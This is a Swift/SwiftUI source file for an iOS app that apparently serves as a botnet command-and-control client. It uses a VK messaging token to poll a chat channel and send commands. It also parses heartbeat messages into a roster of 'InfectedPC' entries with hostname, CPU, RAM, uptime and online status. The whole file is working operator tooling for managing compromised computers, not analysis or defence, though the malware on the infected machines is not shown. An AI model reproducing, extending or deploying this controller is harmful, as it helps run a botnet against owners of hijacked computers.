import SwiftUI

// MARK: - VK Bot Client (iOS 15)

struct VKMessage: Identifiable {
    let id: Int
    let fromId: Int
    let text: String
    let date: Int
    let isFromBot: Bool
}

struct InfectedPC: Identifiable {
    let id: String
    let name: String
    let hostname: String
    let cpus: Int
    let ram: Int
    let uptime: Int
    let lastSeen: Int
    let isOnline: Bool
}

class BotClient: ObservableObject {
    @Published var isConfigured = false
    @Published var isOnline = false
    @Published var isLoading = false
    @Published var messages: [VKMessage] = []
    @Published var infectedPCs: [InfectedPC] = []
    @Published var token = ""
    @Published var peerId = ""
    @Published var errorText = ""
    @Published var logs: [String] = []

    private let defaults = UserDefaults.standard
    private let tokenKey = "vk_token"
    private let peerIdKey = "vk_peer_id"

    func log(_ msg: String) {
        let line = "[\(Date().timeIntervalSince1970)] \(msg)"
        print("🤖 \(line)")
        DispatchQueue.main.async {
            self.logs.append(line)
            if self.logs.count > 50 { self.logs.removeFirst() }
        }
    }

    func loadConfig() {
        token = defaults.string(forKey: tokenKey) ?? ""
        peerId = defaults.string(forKey: peerIdKey) ?? ""
        isConfigured = !token.isEmpty && !peerId.isEmpty
        if isConfigured { refresh() }
    }

    func saveConfig(token: String, peerId: String) {
        defaults.set(token, forKey: tokenKey)
        defaults.set(peerId, forKey: peerIdKey)
        self.token = token
        self.peerId = peerId
        isConfigured = !token.isEmpty && !peerId.isEmpty
        if isConfigured { refresh() }
    }

    func disconnect() {
        defaults.removeObject(forKey: tokenKey)
        defaults.removeObject(forKey: peerIdKey)
        token = ""
        peerId = ""
        isConfigured = false
        isOnline = false
        messages = []
    }

    func refresh() {
        guard isConfigured else { return }
        isLoading = true
        errorText = ""

        let peerIdInt = Int(peerId) ?? 0
        guard peerIdInt != 0 else {
            errorText = "Invalid peer ID"
            isLoading = false
            return
        }

        log("→ messages.getHistory peer_id=\(peerIdInt) count=20")

        var components = URLComponents(string: "https://api.vk.com/method/messages.getHistory")!
        components.queryItems = [
            URLQueryItem(name: "access_token", value: token),
            URLQueryItem(name: "v", value: "5.199"),
            URLQueryItem(name: "peer_id", value: String(peerIdInt)),
            URLQueryItem(name: "count", value: "20")
        ]

        guard let url = components.url else {
            errorText = "Invalid URL"
            isLoading = false
            return
        }

        URLSession.shared.dataTask(with: url) { [weak self] data, response, error in
            DispatchQueue.main.async {
                self?.isLoading = false
                if let error = error {
                    self?.log("← ERROR: \(error.localizedDescription)")
                    self?.errorText = "Error: \(error.localizedDescription)"
                    self?.isOnline = false
                    return
                }
                guard let data = data else {
                    self?.log("← ERROR: No data received")
                    self?.errorText = "No data received"
                    self?.isOnline = false
                    return
                }
                let rawResponse = String(data: data, encoding: .utf8) ?? "<binary>"
                self?.log("← RAW: \(rawResponse)")
                do {
                    let json = try JSONSerialization.jsonObject(with: data) as? [String: Any]
                    if let error = json?["error"] as? [String: Any] {
                        let code = error["error_code"] as? Int ?? 0
                        let msg = error["error_msg"] as? String ?? "Unknown error"
                        self?.log("← ERROR code=\(code) msg=\(msg)")
                        self?.errorText = "VK error: \(msg)"
                        self?.isOnline = false
                        return
                    }
                    if let response = json?["response"] as? [String: Any],
                       let items = response["items"] as? [[String: Any]] {
                        self?.log("← OK: \(items.count) items")
                        self?.isOnline = true
                        self?.errorText = ""
                        var msgs: [VKMessage] = []
                        for item in items {
                            let id = item["id"] as? Int ?? 0
                            let fromId = item["from_id"] as? Int ?? 0
                            let text = item["text"] as? String ?? ""
                            let date = item["date"] as? Int ?? 0
                            let isFromBot = fromId == peerIdInt
                            msgs.append(VKMessage(id: id, fromId: fromId, text: text, date: date, isFromBot: isFromBot))
                        }
                        self?.messages = msgs.reversed()
                        self?.parseInfectedPCs(msgs.reversed())
                    } else {
                        self?.log("← OK: no items in response")
                        self?.errorText = "No messages found"
                        self?.isOnline = false
                    }
                } catch {
                    self?.log("← PARSE ERROR: \(error.localizedDescription)")
                    self?.errorText = "Parse error: \(error.localizedDescription)"
                    self?.isOnline = false
                }
            }
        }.resume()
    }

    func sendMessage(_ text: String) {
        let trimmed = text.trimmingCharacters(in: .whitespaces)
        guard !trimmed.isEmpty, isConfigured else { return }
        isLoading = true

        let peerIdInt = Int(peerId) ?? 0
        guard peerIdInt != 0 else {
            errorText = "Invalid peer ID"
            isLoading = false
            return
        }

        log("→ messages.send peer_id=\(peerIdInt) message=\(trimmed.prefix(50))")

        var components = URLComponents(string: "https://api.vk.com/method/messages.send")!
        components.queryItems = [
            URLQueryItem(name: "access_token", value: token),
            URLQueryItem(name: "v", value: "5.199"),
            URLQueryItem(name: "peer_id", value: String(peerIdInt)),
            URLQueryItem(name: "message", value: trimmed),
            URLQueryItem(name: "random_id", value: String(Int.random(in: 1...2147483647)))
        ]

        guard let url = components.url else {
            errorText = "Invalid URL"
            isLoading = false
            return
        }

        URLSession.shared.dataTask(with: url) { [weak self] data, response, error in
            DispatchQueue.main.async {
                self?.isLoading = false
                if let error = error {
                    self?.log("← ERROR: \(error.localizedDescription)")
                    self?.errorText = "Error: \(error.localizedDescription)"
                    return
                }
                guard let data = data else {
                    self?.log("← ERROR: No data received")
                    self?.errorText = "No data received"
                    return
                }
                let rawResponse = String(data: data, encoding: .utf8) ?? "<binary>"
                self?.log("← RAW: \(rawResponse)")
                do {
                    let json = try JSONSerialization.jsonObject(with: data) as? [String: Any]
                    if let error = json?["error"] as? [String: Any] {
                        let code = error["error_code"] as? Int ?? 0
                        let msg = error["error_msg"] as? String ?? "Unknown error"
                        self?.log("← ERROR code=\(code) msg=\(msg)")
                        self?.errorText = "VK error: \(msg)"
                        return
                    }
                    self?.log("← OK: message sent")
                    self?.errorText = ""
                    self?.refresh()
                } catch {
                    self?.log("← PARSE ERROR: \(error.localizedDescription)")
                    self?.errorText = "Parse error: \(error.localizedDescription)"
                }
            }
        }.resume()
    }

    func parseInfectedPCs(_ msgs: [VKMessage]) {
        var pcs: [String: InfectedPC] = [:]
        let now = Int(Date().timeIntervalSince1970)
        for msg in msgs {
            // Heartbeat format: "🤖 NAME (HOSTNAME) — онлайн\nCPU: X | RAM: Y GB | Uptime: Z min"
            let text = msg.text
            guard text.contains("— онлайн") else { continue }
            let lines = text.components(separatedBy: "\n")
            guard let firstLine = lines.first else { continue }
            let nameMatch = firstLine.range(of: "🤖 ")
            guard let nameStart = nameMatch?.upperBound else { continue }
            let namePart = String(firstLine[nameStart...])
            let hostnameMatch = namePart.range(of: " (")
            guard let hostnameStart = hostnameMatch?.lowerBound else { continue }
            let name = String(namePart[..<hostnameStart]).trimmingCharacters(in: .whitespaces)
            let hostnameEnd = namePart.range(of: ")")
            guard let hostnameEndR = hostnameEnd?.lowerBound else { continue }
            let hostname = String(namePart[hostnameStart...]).replacingOccurrences(of: " (", with: "").replacingOccurrences(of: ")", with: "")
            var cpus = 0
            var ram = 0
            var uptime = 0
            if lines.count > 1 {
                let stats = lines[1]
                let cpuMatch = stats.range(of: "CPU: ")
                if let cpuStart = cpuMatch?.upperBound {
                    let cpuEnd = stats.range(of: " |")?.lowerBound ?? stats.endIndex
                    cpus = Int(stats[cpuStart..<cpuEnd].trimmingCharacters(in: .whitespaces)) ?? 0
                }
                let ramMatch = stats.range(of: "RAM: ")
                if let ramStart = ramMatch?.upperBound {
                    let ramEnd = stats.range(of: " GB")?.lowerBound ?? stats.endIndex
                    ram = Int(stats[ramStart..<ramEnd].trimmingCharacters(in: .whitespaces)) ?? 0
                }
                let uptimeMatch = stats.range(of: "Uptime: ")
                if let uptimeStart = uptimeMatch?.upperBound {
                    let uptimeEnd = stats.range(of: " min")?.lowerBound ?? stats.endIndex
                    uptime = Int(stats[uptimeStart..<uptimeEnd].trimmingCharacters(in: .whitespaces)) ?? 0
                }
            }
            let isOnline = (now - msg.date) < 120
            pcs[name] = InfectedPC(id: name, name: name, hostname: hostname, cpus: cpus, ram: ram, uptime: uptime, lastSeen: msg.date, isOnline: isOnline)
        }
        self.infectedPCs = Array(pcs.values).sorted { $0.name < $1.name }
    }
}




